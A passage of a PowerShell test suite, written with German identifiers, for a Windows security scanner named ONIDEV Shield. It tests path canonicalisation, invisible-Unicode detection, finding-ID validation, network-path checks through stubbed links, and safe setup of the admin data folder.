    $neu = Join-Path $f 'gibt-es-nicht\neu.dll'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $neu -Schwere Niedrig) 'neu: Niedrig'
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $neu) 'neu: ohne Schwere danach gemeldet'
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $neu -Schwere Kritisch) 'neu: jetzt alles unterdrueckt'
    foreach ($s in @('kritisch', 'HOCH', 'Mittel ', ('Hoch' + [char]0x00AD), 'Unbekannt')) {
        Assert-WaechterFehler { Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere $s } ('ungueltige Schwere: ' + $s)
        Assert-WaechterFehler { Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $nuget -Schwere $s } ('ungueltige Schwere (Register): ' + $s)
    }
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel '' -Schwere Info) 'leerer Schluessel: melden'
    Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel '' -Schwere Info) 'leerer Schluessel: nie gemeldet'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Doppelmeldungen: mehrdeutige Namen nie mit dem Nachbarn zusammenlegen (Kollision)' -Skript {
    $o = [System.StringComparison]::Ordinal
    $oi = [System.StringComparison]::OrdinalIgnoreCase
    $basis = 'C:\WaechterTest\gemeldet\a.dll'
    $raender = @(' ', '.', [string][char]0xA0, [string][char]0x85, ' .', '..', ('.' + [string][char]0xA0))
    $alle = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($art in @('Datei', 'Prozess')) {
        $nachbar = Get-WaechterGemeldetSchluessel -Art $art -Schluessel $basis
        Assert-WaechterGleichExakt ($art + '|' + $basis) $nachbar ($art + ': eindeutiger Pfad wie bisher')
        foreach ($r in $raender) {
            $roh = $basis + $r
            $name = $art + ' a.dll + [' + ((@($r.ToCharArray()) | ForEach-Object { Get-WaechterZeichenText $_ }) -join ' ') + ']'
            $s = Get-WaechterGemeldetSchluessel -Art $art -Schluessel $roh
            Assert-WaechterFalsch ([string]::Equals($s, $nachbar, $oi)) ($name + ': nicht der Nachbar a.dll')
            Assert-WaechterGleichExakt ($art + '|\\?\' + $roh) $s ($name + ': exakte Form')
            $formen = @(('\\?\' + $roh), ('\??\' + $roh), ('"' + $roh + '"'), ('"\\?\' + $roh + '" '), ('  ' + $roh), $roh.Replace([char]'\', [char]'/'),
                ($roh + '\'), ('\\?\' + $roh + '\'), ('C:\WaechterTest\x\..\gemeldet\.\a.dll' + $r), ('c:\waechtertest\GEMELDET\A.DLL' + $r))
            foreach ($form in $formen) {
                Assert-WaechterWahr ([string]::Equals($s, (Get-WaechterGemeldetSchluessel -Art $art -Schluessel $form), $oi)) ($name + ': derselbe Eintrag als [' + (ConvertTo-WaechterAnzeigeText $form) + ']')
            }
            Assert-WaechterWahr ($alle.Add($s)) ($name + ': jeder Rand ist eine eigene Datei')
        }
    }
    $k = New-WaechterKontext -Modus Scan -KeineFragen
    Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $basis) 'Nachbar a.dll registriert'
    foreach ($r in $raender) {
        $roh = $basis + $r
        $name = 'Kontext a.dll + [' + ((@($r.ToCharArray()) | ForEach-Object { Get-WaechterZeichenText $_ }) -join ' ') + ']'
        Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $roh) ($name + ': nicht schon gemeldet')
        Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $roh) ($name + ': eigene Meldung')
        Assert-WaechterFalsch (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel ('\\?\' + $roh)) ($name + ': exakte Form ist derselbe Eintrag')
    }
    Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $basis.ToUpperInvariant()) 'Nachbar: Gross-/Kleinschreibung bleibt egal'
    $kelvin = [string][char]0x212A
    $punktI = [string][char]0x130
    $paare = @(
        @{ A = 'Datei'; X = ('C:\WaechterTest\gemeldet\' + $kelvin + '.dll'); Y = 'C:\WaechterTest\gemeldet\k.dll' }
        @{ A = 'Datei'; X = ('C:\WaechterTest\gemeldet\' + $punktI + '.dll'); Y = 'C:\WaechterTest\gemeldet\i.dll' }
        @{ A = 'Registry'; X = ('HKCU:\Software\WaechterTest\' + $kelvin); Y = 'HKCU:\Software\WaechterTest\k' }
        @{ A = 'Aufgabe'; X = ('\WaechterTest\' + $kelvin); Y = '\WaechterTest\k' }
        @{ A = 'Dienst'; X = ('Waechter' + $kelvin); Y = 'Waechterk' }
    )
    foreach ($p in $paare) {
        $kp = New-WaechterKontext -Modus Scan -KeineFragen
        $name = $p.A + ' [' + (ConvertTo-WaechterAnzeigeText $p.X) + ']'
        Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $kp -Art $p.A -Schluessel $p.Y) ($name + ': Nachbar registriert')
        Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $kp -Art $p.A -Schluessel $p.X) ($name + ': nicht derselbe Schluessel')
        Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $kp -Art $p.A -Schluessel $p.X) ($name + ': eigene Meldung')
    }
    $netz = '\\server.example.invalid\f\a.dll'
    foreach ($paar in @(@('%WAECHTER_GIBT_ES_NICHT%\a.dll ', '%WAECHTER_GIBT_ES_NICHT%\a.dll'), @('unter\a.dll.', 'unter\a.dll'), @(($netz + ' '), $netz))) {
        $a = Get-WaechterGemeldetSchluessel -Art Datei -Schluessel $paar[0]
        Assert-WaechterFalsch ([string]::Equals($a, (Get-WaechterGemeldetSchluessel -Art Datei -Schluessel $paar[1]), $oi)) ('nicht absolut: [' + $paar[0] + '] ist nicht [' + $paar[1] + ']')
    }
    Assert-WaechterGleichExakt (Get-WaechterGemeldetSchluessel -Art Datei -Schluessel ($netz + ' ')) (Get-WaechterGemeldetSchluessel -Art Datei -Schluessel '\\?\UNC\server.example.invalid\f\a.dll ') 'Netzwerk: \\?\UNC\ wie \\'
    $sk = Get-WaechterGemeldetSchluessel -Art 'Datei' -Schluessel 'C:\WaechterTest\gemeldet\k.dll'
    Assert-WaechterGleichExakt $sk (Get-WaechterGemeldetSchluessel -Art 'datei' -Schluessel 'C:\WaechterTest\gemeldet\k.dll') 'Art klein geschrieben: kanonisch'
    $wurf = $false
    try { $null = Get-WaechterGemeldetSchluessel -Art ('Datei' + [string][char]0x200D) -Schluessel 'C:\WaechterTest\x' } catch { $wurf = $true }
    Assert-WaechterWahr $wurf 'Art mit unsichtbarem Zeichen wirft'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Unsichtbare Zeichen: gemeinsame Menge, Kontextregel, Befehl-Indikator' -Skript {
    $zeichen = { param([int]$Code) if ($Code -gt 0xFFFF) { return [char]::ConvertFromUtf32($Code) } return [string][char]$Code }
    $codes = @(0xFEFF, 0x00A0, 0x2007, 0x202F, 0x205F, 0x034F, 0x061C, 0x2065, 0x206A, 0x206F, 0xFFF9, 0xFFFB, 0xFE00, 0xFE0F, 0xE0041, 0xE007F,
               0x0001, 0x001B, 0x007F, 0x0085, 0x00AD, 0x200B, 0x200D, 0x200E, 0x202E, 0x2066, 0x2028, 0x3164, 0x115F, 0x180E, 0x1D173)
    foreach ($c in $codes) {
        $erwartet = 'U+' + $c.ToString('X4')
        $u = Get-WaechterUnsichtbar -Text ('a' + (& $zeichen $c) + 'b')
        Assert-WaechterGleichExakt $erwartet ($u.Codes -join ',') ('erkannt: ' + $erwartet)
        Assert-WaechterGleichExakt ('a<' + $erwartet + '>b') $u.Anzeige ('Anzeige: ' + $erwartet)
        Assert-WaechterGleichExakt 'ab' $u.Bereinigt ('Bereinigt: ' + $erwartet)
        $r = Test-WaechterBefehl -Text ('cmd.exe /c Write-Output te' + (& $zeichen $c) + 'st')
        Assert-WaechterEnthaelt $r.Indikatoren 'unsichtbare-zeichen' ('Befehl-Indikator: ' + $erwartet)
    }
    $emoji = (& $zeichen 0x1F468) + (& $zeichen 0x200D) + (& $zeichen 0x1F469)
    $herz = (& $zeichen 0x2764) + (& $zeichen 0xFE0F)
    $devanagari = (& $zeichen 0x0915) + (& $zeichen 0x094D) + (& $zeichen 0x200D) + (& $zeichen 0x0937)
    foreach ($t in @($emoji, $herz, $devanagari, ('a' + (& $zeichen 0x3000) + 'b'), ("a`tb`r`nc"), ('abc' + [char]0), 'Gruesse aus Koeln')) {
        Assert-WaechterGleich 0 (Get-WaechterUnsichtbar -Text $t).Anzahl ('kein Fehlalarm: ' + (ConvertTo-WaechterAnzeigeText $t))
        Assert-WaechterFalsch ((Test-WaechterBefehl -Text ('Write-Output ' + $t)).Indikatoren -contains 'unsichtbare-zeichen') 'Befehl ohne Indikator'
    }
    Assert-WaechterGleichExakt 'U+200D' ((Get-WaechterUnsichtbar -Text ((& $zeichen 0x200D) + 'C:\Windows')).Codes -join ',') 'ZWJ am Anfang'
    Assert-WaechterGleichExakt 'U+D800' ((Get-WaechterUnsichtbar -Text ('a' + [char]0xD800 + 'b')).Codes -join ',') 'einzelnes Ersatzzeichen'
    $f = Find-WaechterUnsichtbareZeichen -Text ([string][char]0xFEFF + "Zeile 1`nZ" + [string][char]0x2066 + 'eile 2')
    Assert-WaechterGleich 1 @($f).Count 'eine Fundstelle'
    Assert-WaechterGleich 2 $f[0].Zeile 'Zeile'
    Assert-WaechterGleichExakt 'U+2066' $f[0].Code 'Code'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Fund-Id-Helfer: Test-/Register-WaechterFundId, Send-WaechterFundEreignis' -Skript {
    $daten = Join-Path (Get-WaechterPfad -Art Fixtures) 'nicht-angelegt'
    $null = New-WaechterKontext -Modus Scan -DatenOrdner $daten -KeineFragen -OhneStandardProjekte
    foreach ($ok in @('SYS-0123456789abcdef', 'PERS-0123456789abcdef-2', 'a', ('A' * 80))) { Assert-WaechterWahr (Test-WaechterFundId $ok) ('gueltig: ' + $ok) }
    foreach ($nein in @($null, '', ('A' * 81), 'SYS 1', 'SYS_1', 'SYS-1.', ('SYS-1' + [char]0x202E), ('SYS-' + [char]0x212A), ('SYS-1' + [char]10))) {
        Assert-WaechterFalsch (Test-WaechterFundId $nein) ('ungueltig: ' + (ConvertTo-WaechterAnzeigeText ([string]$nein)))
    }
    Assert-WaechterWahr (Register-WaechterFundId -Id 'TEST-1' -Material 'inhalt a') 'freie Id reserviert'
    Assert-WaechterWahr (Register-WaechterFundId -Id 'test-1' -Material 'inhalt a') 'gleiche Id (andere Schreibweise), gleiches Material'
    Assert-WaechterFalsch (Register-WaechterFundId -Id 'TEST-1' -Material 'inhalt b') 'anderes Material: Id vergeben'
    $parameter = @{ Modul = 'System'; Kategorie = 'K'; Schwere = 'Info'; Titel = 'T'; Beschreibung = 'B'; Ort = 'C:\WaechterTest\id.txt'; Wert = 'Write-Output test'; OhneEreignis = $true }
    $f = New-WaechterFund @parameter
    $null = New-WaechterKontext -Modus Scan -DatenOrdner $daten -KeineFragen -OhneStandardProjekte
    Assert-WaechterWahr (Register-WaechterFundId -Id $f.Id -Material 'orchestrator|anderer Inhalt') 'Orchestrator reserviert die Basis-Id'
    Assert-WaechterGleich ($f.Id + '-2') (New-WaechterFund @parameter).Id 'New-WaechterFund weicht auf -2 aus'
    $alterWriter = $script:WaechterEreignisWriter
    $alteAusgabe = $script:WaechterAusgabe
    $sw = New-Object System.IO.StringWriter
    try {
        Assert-WaechterFalsch (Send-WaechterFundEreignis -Fund $f) 'Konsole: nichts gesendet'
        $script:WaechterEreignisWriter = $sw
        $script:WaechterAusgabe = 'JsonStream'
        Assert-WaechterWahr (Send-WaechterFundEreignis -Fund $f) 'erstes Ereignis gesendet'
        Assert-WaechterFalsch (Send-WaechterFundEreignis -Fund $f) 'zweites Ereignis derselben Id nicht'
        $gross = $f.PSObject.Copy(); $gross.Id = $f.Id.ToUpperInvariant()
        Assert-WaechterFalsch (Send-WaechterFundEreignis -Fund $gross) 'andere Schreibweise derselben Id nicht'
        $rlo = $f.PSObject.Copy(); $rlo.Id = $f.Id + [char]0x202E
        Assert-WaechterFalsch (Send-WaechterFundEreignis -Fund $rlo) 'ungueltige Id: kein Ereignis'
    } finally {
        $script:WaechterAusgabe = $alteAusgabe
        $script:WaechterEreignisWriter = $alterWriter
    }
    $zeilen = @($sw.ToString() -split "`r?`n" | Where-Object { $_ -ne '' })
    Assert-WaechterGleich 1 $zeilen.Count 'genau ein fund-Ereignis'
    $null = New-WaechterKontext -Modus Scan -DatenOrdner $daten -KeineFragen -OhneStandardProjekte
    $sw2 = New-Object System.IO.StringWriter
    try {
        $script:WaechterEreignisWriter = $sw2
        $script:WaechterAusgabe = 'JsonStream'
        Assert-WaechterWahr (Send-WaechterFundEreignis -Fund $f) 'neuer Lauf: Ereignis wieder gesendet'
    } finally {
        $script:WaechterAusgabe = $alteAusgabe
        $script:WaechterEreignisWriter = $alterWriter
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Find-WaechterFund: ordinal, nur gueltige Ids, doppelte Id gilt als nicht gefunden' -Skript {
    $a = [pscustomobject]@{ Id = 'SYS-0000000000000001' }
    $a2 = [pscustomobject]@{ Id = 'sys-0000000000000001' }
    $b = [pscustomobject]@{ Id = 'SYS-0000000000000002' }
    $rlo = [pscustomobject]@{ Id = ('SYS-0000000000000003' + [char]0x202E) }
    $c = [pscustomobject]@{ Id = 'SYS-0000000000000004' }
    $r = Find-WaechterFund -Funde @($a, $b, $a2, $rlo, $c, $null) -Ids @('SYS-0000000000000001', 'sys-0000000000000002', 'SYS-0000000000000003',
        ('SYS-0000000000000004' + [char]0x200D), 'SYS-0000000000000004', 'SYS-ffffffffffffffff')
    Assert-WaechterGleich 2 $r.Count 'zwei eindeutige Treffer'
    Assert-WaechterWahr ([object]::ReferenceEquals($b, $r['SYS-0000000000000002'])) 'Gross/Klein egal'
    Assert-WaechterWahr ([object]::ReferenceEquals($c, $r['SYS-0000000000000004'])) 'exakte Id'
    Assert-WaechterFalsch ($r.ContainsKey('SYS-0000000000000001')) 'doppelte Id (andere Schreibweise): nicht gefunden'
    Assert-WaechterFalsch ($r.ContainsKey('SYS-0000000000000003')) 'Fund mit ungueltiger Id wird nie gefunden'
    Assert-WaechterFalsch ($r.ContainsKey(('SYS-0000000000000004' + [char]0x200D))) 'angefragte Id mit U+200D ist ungueltig'
    Assert-WaechterGleich 0 (Find-WaechterFund -Funde @() -Ids @('SYS-1')).Count 'leere Fundliste'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Aktion: Typ/Methode ordinal, mehrdeutige Schluessel ungueltig, Hashtables ordinal' -Skript {
    $zwj = [string][char]0x200D
    $rlo = [string][char]0x202E
    Assert-WaechterWahr ($null -ne (Test-WaechterAktion -Aktion @{ Typ = ('Datei' + $rlo); Pfad = 'C:\WaechterTest\x.txt' })) 'Typ mit U+202E ungueltig'
    Assert-WaechterWahr ($null -eq (Test-WaechterAktion -Aktion @{ Typ = 'datei'; Pfad = 'C:\WaechterTest\x.txt' })) 'Typ ohne Gross/Klein gueltig'
    Assert-WaechterFehler { New-WaechterAktion -Typ ('Datei' + $rlo) -Pfad 'C:\WaechterTest\x.txt' } 'New-WaechterAktion: Typ mit U+202E'
    Assert-WaechterGleichExakt 'Datei' (New-WaechterAktion -Typ 'datei' -Pfad 'C:\WaechterTest\x.txt')['Typ'] 'New-WaechterAktion schreibt den Typ kanonisch'
    $o = ConvertFrom-Json ('{"Typ":"Keine","Typ' + $zwj + '":"Datei","Pfad":"C:\\WaechterTest\\x.txt"}')
    Assert-WaechterWahr ($null -ne (Test-WaechterAktion -Aktion $o)) 'zweiter Typ-Schluessel mit U+200D: ungueltig'
    $h = ConvertTo-WaechterHashtable $o
    Assert-WaechterGleich 3 $h.Count 'ordinal: beide Schluessel bleiben getrennt'
    Assert-WaechterGleichExakt 'Keine' $h['Typ'] 'Typ wird nicht ueberschrieben'
    $hash = 'a' * 64
    $mitDetails = ConvertFrom-Json ('{"Typ":"DateiBereinigen","Pfad":"C:\\WaechterTest\\x.ps1","Methode":"Zeilen","Details":{"DateiHash":"' + $hash +
        '","Zeile":1,"Ausschnitt":"x","Zeilen":[1],"Zeilen' + $zwj + '":[2]}}')
    Assert-WaechterWahr ($null -ne (Test-WaechterAktion -Aktion $mitDetails)) 'mehrdeutiger Schluessel in Details: ungueltig'
    $klein = ConvertFrom-Json ('{"typ":"dateibereinigen","Pfad":"C:\\WaechterTest\\x.ps1","methode":"zeilen","Details":{"DateiHash":"' + $hash + '","Zeile":1,"Ausschnitt":"x","Zeilen":[1]}}')
    $k = ConvertTo-WaechterAktionKanonisch -Aktion $klein
    Assert-WaechterGleichExakt 'DateiBereinigen' $k['Typ'] 'Typ kanonisch'
    Assert-WaechterGleichExakt 'Zeilen' $k['Methode'] 'Methode kanonisch'
    $namen = [string[]]@($k.Keys)
    Assert-WaechterWahr ([Array]::IndexOf($namen, 'Typ') -ge 0 -and [Array]::IndexOf($namen, 'Methode') -ge 0) 'Schluessel in Protokoll-Schreibweise'
    Assert-WaechterGleich $null (ConvertTo-WaechterAktionKanonisch -Aktion $o) 'ungueltige Aktion -> $null'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Produktname: ONIDEV Shield in Titel, Bericht und Datenordner' -Skript {
    Assert-WaechterGleichExakt 'ONIDEV Shield' $script:WaechterProdukt 'Produkt'
    Assert-WaechterGleichExakt 'Entwickelt von Oni' $script:WaechterCreator 'Creator'
    Assert-WaechterWahr ($script:WaechterTitel.StartsWith('ONIDEV Shield', [System.StringComparison]::Ordinal)) ('Titel: ' + $script:WaechterTitel)
    Assert-WaechterWahr (Test-WaechterBerichtProdukt $script:WaechterTitel) 'aktueller Berichtstitel'
    Assert-WaechterFalsch (Test-WaechterBerichtProdukt 'ONIDEV SHIELD - Waechter-Engine') 'Titel wird ordinal geprueft'
    Assert-WaechterFalsch (Test-WaechterBerichtProdukt 'ONIDEV Shield') 'nur ganze Titel'
    $std = Get-WaechterStandardDatenOrdner
    if ($null -ne $std) { Assert-WaechterWahr ($std.EndsWith('\ONIDEV\Shield', [System.StringComparison]::Ordinal)) ('Datenordner: ' + $std) }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Netzwerkpfade: Form, Links ins Netz per Stub, Datei-Helfer fail-closed' -Skript {
    foreach ($p in @('\\server.example.invalid\x', '//203.0.113.5/x', '\\?\UNC\s\x', '\??\UNC\s\x', '\Device\Mup\s\x', 'file:///C:/x')) {
        Assert-WaechterWahr (Test-WaechterNetzwerkPfad $p) ('Netzwerkform: ' + $p)
    }
    foreach ($p in @('C:\Windows\x', '\\?\C:\x', '%SystemRoot%\x')) { Assert-WaechterFalsch (Test-WaechterNetzwerkPfad $p) ('lokal: ' + $p) }
    & {
        function Get-WaechterPfadAttribute { param([string]$Pfad)
            $o = [System.StringComparison]::OrdinalIgnoreCase
            if ([string]::Equals($Pfad, 'C:\WaechterStub\j', $o) -or [string]::Equals($Pfad, 'C:\WaechterStub\k', $o)) { return [System.IO.FileAttributes]'Directory, ReparsePoint' }
            if ($Pfad.StartsWith('C:\WaechterStub\j\', $o)) { throw 'Stub: hinter dem Link ins Netz darf nichts gelesen werden' }
            if ([string]::Equals($Pfad, 'C:\WaechterStub\o.exe', $o)) { return [System.Enum]::ToObject([System.IO.FileAttributes], 0x400420) }
            return [System.IO.FileAttributes]::Directory
        }
        function Get-WaechterLinkDaten { param([string]$Pfad)
            $o = [System.StringComparison]::OrdinalIgnoreCase
            if ([string]::Equals($Pfad, 'C:\WaechterStub\j', $o)) { return [pscustomobject]@{ Pfad = $Pfad; IstLink = $true; Typ = 'Junction'; Ziel = 'UNC\server.example.invalid\freigabe'; Fehler = $null } }
            if ([string]::Equals($Pfad, 'C:\WaechterStub\k', $o)) { return [pscustomobject]@{ Pfad = $Pfad; IstLink = $true; Typ = 'SymbolicLink'; Ziel = 'C:\WaechterStub\j\tiefer'; Fehler = $null } }
            throw ('Stub: Link-Daten unerwartet gelesen: ' + $Pfad)
        }
        function Test-WaechterNetzLaufwerk { param([string]$Buchstabe) return $false }
        Clear-WaechterNetzwerkCache
        try {
            $r = Get-WaechterNetzwerkPruefung -Pfad 'C:\WaechterStub\j\datei.exe'
            Assert-WaechterWahr ($r.IstNetzwerk -and -not $r.Ok) 'Junction ins Netz erkannt'
            Assert-WaechterGleichExakt 'C:\WaechterStub\j' $r.LinkPfad 'LinkPfad'
            $r = Get-WaechterNetzwerkPruefung -Pfad 'C:\WaechterStub\k\datei.exe'
            Assert-WaechterWahr ($r.IstNetzwerk -and -not $r.Ok) 'Link-Kette ins Netz erkannt'
            $r = Get-WaechterNetzwerkPruefung -Pfad 'C:\WaechterStub\o.exe'
            Assert-WaechterWahr ($r.Ok -and $r.NurOnline) 'nur online'
            Assert-WaechterGleich $null (Get-WaechterDateiHash -Pfad 'C:\WaechterStub\j\datei.exe') 'Hash: kein Zugriff'
            $pe = Get-WaechterPEInfo -Pfad 'C:\WaechterStub\j\datei.exe'
            Assert-WaechterWahr ($pe.NichtGeprueft -and ([string]$pe.Grund).StartsWith('Netzwerkpfad, nicht geprueft', [System.StringComparison]::Ordinal)) 'PE-Info: nicht geprueft mit Grund'
            $sig = Get-WaechterSignatur -Pfad 'C:\WaechterStub\j\datei.exe'
            Assert-WaechterGleichExakt 'NichtGeprueft' $sig.Status 'Signatur: nicht geprueft'
            $txt = Read-WaechterTextDatei -Pfad 'C:\WaechterStub\o.exe'
            Assert-WaechterWahr $txt.NichtGeprueft 'Textdatei nur online: nicht gelesen'
            Assert-WaechterGleichExakt 'C:\WaechterStub\j' (Get-WaechterUmleitung -Pfad 'C:\WaechterStub\j\x') 'Umleitung'
            Assert-WaechterGleich $null (Resolve-WaechterProgrammPfad 'C:\WaechterStub\j\datei.exe' -NurWennExistiert) 'Resolve -NurWennExistiert: kein Zugriff'
        } finally { Clear-WaechterNetzwerkCache }
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Admin-Datenordner: nicht blockierbar, fremder Inhalt nie verwendet (Stubs)' -Skript {
    $ordner = New-WaechterTestOrdner 'admin'
    try {
        $b43Sicher = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
        $b43Gesperrt = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
        $b43Zustand = @{ MoveFehler = 0; Wettlauf = 0 }
        function Get-WaechterOrdnerSchutz { param([string]$Pfad, [switch]$Vorfahr, [switch]$MitEltern)
            $b43Voll = $Pfad.TrimEnd([char]'\')
            $b43Ok = ([bool]$Vorfahr -or $b43Sicher.Contains($b43Voll))
            $b43Grund = $null
            if (-not $b43Ok) { $b43Grund = 'Besitzer ist nicht SYSTEM/Administratoren/TrustedInstaller: S-1-5-21-0-0-0-1001' }
            return [pscustomobject]@{ Pfad = $b43Voll; Ok = $b43Ok; Geschuetzt = $b43Ok; Grund = $b43Grund; Umleitung = $null }
        }
        function New-WaechterGeschuetzterOrdner { param([string]$Pfad)
            [void][System.IO.Directory]::CreateDirectory($Pfad)
            if ($b43Zustand.Wettlauf -gt 0) { $b43Zustand.Wettlauf--; return }
            [void]$b43Sicher.Add($Pfad.TrimEnd([char]'\'))
        }
        function Move-WaechterBeiseite { param([string]$Pfad, [string]$Ziel, [switch]$IstOrdner)
            if ($b43Gesperrt.Contains($Pfad)) { throw (New-Object System.IO.IOException('Stub: Ordner wird von einem anderen Prozess verwendet.')) }
            if ($b43Zustand.MoveFehler -gt 0) { $b43Zustand.MoveFehler--; throw (New-Object System.IO.IOException('Stub: Ziel existiert bereits.')) }
            [System.IO.Directory]::Move($Pfad, $Ziel)
        }
        $meldungMit = { param($Ergebnis, [string]$Text) foreach ($m in $Ergebnis.Meldungen) { if ($m.Contains('NICHT uebernommen') -and $m.Contains($Text)) { return $true } }; return $false }

        $basis = Join-Path $ordner 'PD1'
        [void][System.IO.Directory]::CreateDirectory($basis)
        $r = Initialize-WaechterAdminDatenOrdner -Basis $basis -IstAdmin $true
        Assert-WaechterWahr $r.Ok ('frisch: ' + $r.Grund)
        Assert-WaechterGleich ($basis + '\ONIDEV\Shield') $r.Pfad 'Standardpfad'
        Assert-WaechterFalsch $r.IstErsatz 'kein Ersatzordner'
        $r = Initialize-WaechterAdminDatenOrdner -Basis $basis -IstAdmin $false
        Assert-WaechterFalsch $r.Ok 'ohne Adminrechte nie'

        $basis = Join-Path $ordner 'PD2'
        $fremd = $basis + '\ONIDEV'
        [void][System.IO.Directory]::CreateDirectory($fremd + '\Shield\Berichte')
        [System.IO.File]::WriteAllText($fremd + '\Shield\Berichte\Bericht_fremd.json', '{}')
        $b43Zustand.MoveFehler = 2
        $r = Initialize-WaechterAdminDatenOrdner -Basis $basis -IstAdmin $true
        Assert-WaechterWahr $r.Ok ('fremd: ' + $r.Grund)
        Assert-WaechterGleich ($basis + '\ONIDEV\Shield') $r.Pfad 'wieder der Standardpfad'
        Assert-WaechterFalsch $r.IstErsatz 'kein Ersatzordner noetig'
        Assert-WaechterWahr (& $meldungMit $r $fremd) 'Meldung nennt den fremden Ordner'
        Assert-WaechterFalsch ([System.IO.File]::Exists($r.Pfad + '\Berichte\Bericht_fremd.json')) 'fremder Inhalt wird nicht verwendet'
        $beiseite = @([System.IO.Directory]::GetDirectories($basis, 'ONIDEV.unsicher-*'))
        Assert-WaechterGleich 1 $beiseite.Count 'genau ein beiseite gelegter Ordner'
        Assert-WaechterWahr ([System.IO.Path]::GetFileName($beiseite[0]) -cmatch '^ONIDEV\.unsicher-[0-9]{14}-[0-9a-f]{8}\z') ('Zufallsname: ' + $beiseite[0])
        Assert-WaechterWahr ([System.IO.File]::Exists($beiseite[0] + '\Shield\Berichte\Bericht_fremd.json')) 'nichts geloescht'

        $basis = Join-Path $ordner 'PD3'
        [void][System.IO.Directory]::CreateDirectory($basis + '\ONIDEV')
        [void]$b43Gesperrt.Add($basis + '\ONIDEV')
        [void][System.IO.Directory]::CreateDirectory($basis + '\ONIDEV-0123456789abcdef\Shield')
        $r = Initialize-WaechterAdminDatenOrdner -Basis $basis -IstAdmin $true
        Assert-WaechterWahr $r.Ok ('blockiert: ' + $r.Grund)
        Assert-WaechterWahr $r.IstErsatz 'Ersatzordner'
        Assert-WaechterWahr ($r.Pfad -cmatch ('^' + [regex]::Escape($basis) + '\\ONIDEV-[0-9a-f]{16}\\Shield\z')) ('Ersatzpfad: ' + $r.Pfad)
        Assert-WaechterFalsch ([string]::Equals($r.Pfad, $basis + '\ONIDEV-0123456789abcdef\Shield', [System.StringComparison]::OrdinalIgnoreCase)) 'fremder Ersatzordner nicht verwendet'
        Assert-WaechterWahr (& $meldungMit $r ($basis + '\ONIDEV')) 'Meldung nennt den blockierenden Ordner'
        $r2 = Initialize-WaechterAdminDatenOrdner -Basis $basis -IstAdmin $true
        Assert-WaechterWahr ($r2.Ok -and $r2.IstErsatz) 'zweiter Lauf: Ersatz'
        Assert-WaechterGleich $r.Pfad $r2.Pfad 'Ersatzordner wird wiederverwendet'

        $basis = Join-Path $ordner 'PD5'
        [void][System.IO.Directory]::CreateDirectory($basis)
        $b43Zustand.Wettlauf = 1
        $r = Initialize-WaechterAdminDatenOrdner -Basis $basis -IstAdmin $true
        Assert-WaechterWahr ($r.Ok -and -not $r.IstErsatz) ('Wettlauf: ' + $r.Grund)
        Assert-WaechterWahr (& $meldungMit $r ($basis + '\ONIDEV')) 'Meldung zum Wettlauf'
    } finally { Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'Textvergleiche: StartsWith/EndsWith/IndexOf ohne StringComparison (nur Hinweis)' -Skript {
    $basis = Get-WaechterPfad -Art Basis
    $dateien = [System.Collections.Generic.List[string]]::new()
    $dateien.Add((Join-Path $basis 'Waechter.ps1'))
    foreach ($unter in @('lib', 'modules')) { foreach ($d in [System.IO.Directory]::GetFiles((Join-Path $basis $unter), '*.ps1')) { $dateien.Add($d) } }
    $stellen = [System.Collections.Generic.List[string]]::new()
    $o = [System.StringComparison]::Ordinal
    foreach ($datei in $dateien) {
        $tok = $null; $err = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($datei, [ref]$tok, [ref]$err)
        foreach ($a in $ast.FindAll({ param($k) $k -is [System.Management.Automation.Language.InvokeMemberExpressionAst] }, $true)) {
            $name = [string]$a.Member.Extent.Text
            if ($null -eq $a.Arguments) { continue }
            $args1 = @($a.Arguments | Where-Object { $null -ne $_ })
            if ($args1.Count -eq 0) { continue }
            $mitVergleich = $false
            foreach ($x in $args1) { if ($x.Extent.Text.IndexOf('StringComparison', $o) -ge 0 -or $x.Extent.Text.IndexOf('Comparison]::', $o) -ge 0) { $mitVergleich = $true } }
            if ($mitVergleich) { continue }
            $text = ($args1[0] -is [System.Management.Automation.Language.StringConstantExpressionAst] -or $args1[0] -is [System.Management.Automation.Language.ExpandableStringExpressionAst])
            $nurText = ($args1.Count -eq 1 -or ($args1[1] -is [System.Management.Automation.Language.ConstantExpressionAst] -and $args1[1].Value -is [int]))
            $treffer = (([string]::Equals($name, 'StartsWith', [System.StringComparison]::OrdinalIgnoreCase) -or [string]::Equals($name, 'EndsWith', [System.StringComparison]::OrdinalIgnoreCase)) -and $args1.Count -eq 1) -or
                (([string]::Equals($name, 'IndexOf', [System.StringComparison]::OrdinalIgnoreCase) -or [string]::Equals($name, 'LastIndexOf', [System.StringComparison]::OrdinalIgnoreCase)) -and $text -and $nurText)
